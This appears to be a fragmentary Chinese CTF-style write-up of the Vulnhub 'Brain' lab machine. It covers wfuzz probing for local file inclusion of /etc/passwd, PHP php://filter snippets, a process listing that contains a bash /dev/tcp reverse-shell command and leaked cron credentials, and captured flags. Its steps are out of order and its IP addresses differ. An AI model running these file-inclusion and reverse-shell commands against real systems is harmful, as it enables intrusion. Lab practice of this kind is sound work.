---
date: 2024-10-25T20:47:32+08:00
title : 'Vulnhub-Brain'
categories:
  - Target Machine
tags:
  - vulnhub
---

```text
$ wfuzz -w /usr/share/wordlists/seclists/Discovery/Web-Content/directory-list-1.0.txt -u http://192.168.231.21/index.php?FUZZ=../../../../../etc/passwd
```

测文件包含

```text
<?php

# 省略 write=
file_put_contents('php://filter/convert.base64-encode/resource=./file.txt', 'Hello World');

# 获取 base64 编码后的内容
$content = file_get_contents('php://filter/resource=./file.txt');
var_dump($content);

# 通过 convert.base64-decode 过滤器数据流进行 base64 解码操作
$content = file_get_contents('php://filter/read=convert.base64-decode/resource=./file.txt');
var_dump($content);

www-data@brain:/var/www/html$ ps -ef
ps -ef
UID        PID  PPID  C STIME TTY          TIME CMD
root         1     0  0 08:28 ?        00:00:00 /sbin/init
root         2     0  0 08:28 ?        00:00:00 [kthreadd]
root         3     2  0 08:28 ?        00:00:00 [rcu_gp]
root         4     2  0 08:28 ?        00:00:00 [rcu_par_gp]
root         6     2  0 08:28 ?        00:00:00 [kworker/0:0H-kblockd]
root         8     2  0 08:28 ?        00:00:00 [mm_percpu_wq]
root         9     2  0 08:28 ?        00:00:00 [ksoftirqd/0]
root        10     2  0 08:28 ?        00:00:01 [rcu_sched]
root        11     2  0 08:28 ?        00:00:00 [rcu_bh]
root        12     2  0 08:28 ?        00:00:00 [migration/0]
root        14     2  0 08:28 ?        00:00:00 [cpuhp/0]
root        15     2  0 08:28 ?        00:00:00 [kdevtmpfs]
root        16     2  0 08:28 ?        00:00:00 [netns]
root        17     2  0 08:28 ?        00:00:00 [kauditd]
root        18     2  0 08:28 ?        00:00:00 [khungtaskd]
root        19     2  0 08:28 ?        00:00:00 [oom_reaper]
root        20     2  0 08:28 ?        00:00:00 [writeback]
root        21     2  0 08:28 ?        00:00:00 [kcompactd0]
root        22     2  0 08:28 ?        00:00:00 [ksmd]
root        23     2  0 08:28 ?        00:00:00 [khugepaged]
root        24     2  0 08:28 ?        00:00:00 [crypto]
root        25     2  0 08:28 ?        00:00:00 [kintegrityd]
root        26     2  0 08:28 ?        00:00:00 [kblockd]
root        27     2  0 08:28 ?        00:00:00 [edac-poller]
root        28     2  0 08:28 ?        00:00:00 [devfreq_wq]
root        29     2  0 08:28 ?        00:00:00 [watchdogd]
root        30     2  0 08:28 ?        00:00:00 [kswapd0]
root        48     2  0 08:28 ?        00:00:00 [kthrotld]
root        49     2  0 08:28 ?        00:00:00 [ipv6_addrconf]
root        50     2  0 08:28 ?        00:00:00 [kworker/u2:1-flush-8:0]
root        59     2  0 08:28 ?        00:00:00 [kstrp]
root       101     2  0 08:28 ?        00:00:00 [ata_sff]
root       103     2  0 08:28 ?        00:00:00 [scsi_eh_0]
root       104     2  0 08:28 ?        00:00:00 [scsi_eh_1]
root       106     2  0 08:28 ?        00:00:00 [scsi_tmf_0]
root       107     2  0 08:28 ?        00:00:00 [scsi_tmf_1]
root       109     2  0 08:28 ?        00:00:00 [scsi_eh_2]
root       111     2  0 08:28 ?        00:00:00 [scsi_tmf_2]
root       112     2  0 08:28 ?        00:00:00 [kworker/u2:2-events_unbound]
root       154     2  0 08:28 ?        00:00:00 [kworker/0:1H-kblockd]
root       184     2  0 08:28 ?        00:00:00 [kworker/u3:0]
root       186     2  0 08:28 ?        00:00:00 [jbd2/sda1-8]
root       187     2  0 08:28 ?        00:00:00 [ext4-rsv-conver]
root       218     1  0 08:28 ?        00:00:00 /lib/systemd/systemd-journald
root       239     1  0 08:28 ?        00:00:00 /lib/systemd/systemd-udevd
systemd+   257     1  0 08:28 ?        00:00:00 /lib/systemd/systemd-timesyncd
root       288     2  0 08:28 ?        00:00:00 [ttm_swap]
root       294     2  0 08:28 ?        00:00:00 [irq/18-vmwgfx]
root       314     1  0 08:28 ?        00:00:00 /usr/sbin/cron -f
root       315     1  0 08:28 ?        00:00:00 /lib/systemd/systemd-logind
message+   316     1  0 08:28 ?        00:00:00 /usr/bin/dbus-daemon --system --address=systemd: --nofork --nopidfile --systemd-activation --syslog-only
root       317     1  0 08:28 ?        00:00:00 /usr/sbin/rsyslogd -n -iNONE
root       323   314  0 08:28 ?        00:00:00 /usr/sbin/CRON -f
root       342     1  0 08:28 ?        00:00:00 /sbin/dhclient -4 -v -i -pf /run/dhclient.enp0s3.pid -lf /var/lib/dhcp/dhclient.enp0s3.leases -I -df /var/lib/dhcp/dhclient6.enp0s3.leases enp0s3
root       345   323  0 08:28 ?        00:00:00 /bin/sh -c /root/.debug/ben:B3nP4zz
root       348   345  0 08:28 ?        00:00:00 /bin/bash /root/.debug/ben:B3nP4zz
root       351     1  0 08:28 tty1     00:00:00 /sbin/agetty -o -p -- \u --noclear tty1 linux
root       362   348  0 08:28 ?        00:00:00 sleep 999999999999999
root       371     1  0 08:28 ?        00:00:00 /usr/sbin/sshd -D
root       424     1  0 08:28 ?        00:00:00 /usr/sbin/apache2 -k start
www-data   569   424  0 08:28 ?        00:00:00 /usr/sbin/apache2 -k start
www-data   570   424  0 08:28 ?        00:00:00 /usr/sbin/apache2 -k start
www-data   571   424  0 08:28 ?        00:00:00 /usr/sbin/apache2 -k start
www-data   572   424  0 08:28 ?        00:00:00 /usr/sbin/apache2 -k start
www-data   573   424  0 08:28 ?        00:00:00 /usr/sbin/apache2 -k start
www-data   785   424  0 09:45 ?        00:00:00 /usr/sbin/apache2 -k start
www-data   786   424  0 09:45 ?        00:00:00 /usr/sbin/apache2 -k start
www-data   787   424  0 09:45 ?        00:00:03 /usr/sbin/apache2 -k start
www-data   788   424  0 09:45 ?        00:00:00 /usr/sbin/apache2 -k start
www-data   793   424  0 09:45 ?        00:00:00 /usr/sbin/apache2 -k start
www-data   866   786  0 10:26 ?        00:00:00 sh -c bash -c "bash -i >& /dev/tcp/192.168.29.75/1234 0>&1"
www-data   867   866  0 10:26 ?        00:00:00 bash -c bash -i >& /dev/tcp/192.168.29.75/1234 0>&1
www-data   868   867  0 10:26 ?        00:00:00 bash -i
root       871     2  0 10:27 ?        00:00:00 [kworker/0:1-ata_sff]
root       903     2  0 10:32 ?        00:00:00 [kworker/0:0-ata_sff]
root     12816     2  0 10:38 ?        00:00:00 [kworker/0:2-events]
www-data 12872   868  0 10:42 ?        00:00:00 ps -ef


Target: http://192.168.29.21/index.php?FUZZ=../../../../../etc/passwd
Total requests: 141708

=====================================================================
ID           Response   Lines    Word       Chars       Payload
=====================================================================

000005774:   200        33 L     64 W       1750 Ch     "include"

ben@brain:~$ cat user.txt
4be68799a5cef6a6e2b36379e8ae2759
```

sudo -l 能够直接读

```text
root@brain:~$ cat root.txt
08c391c2d775390f54ee859d7395ac68
```
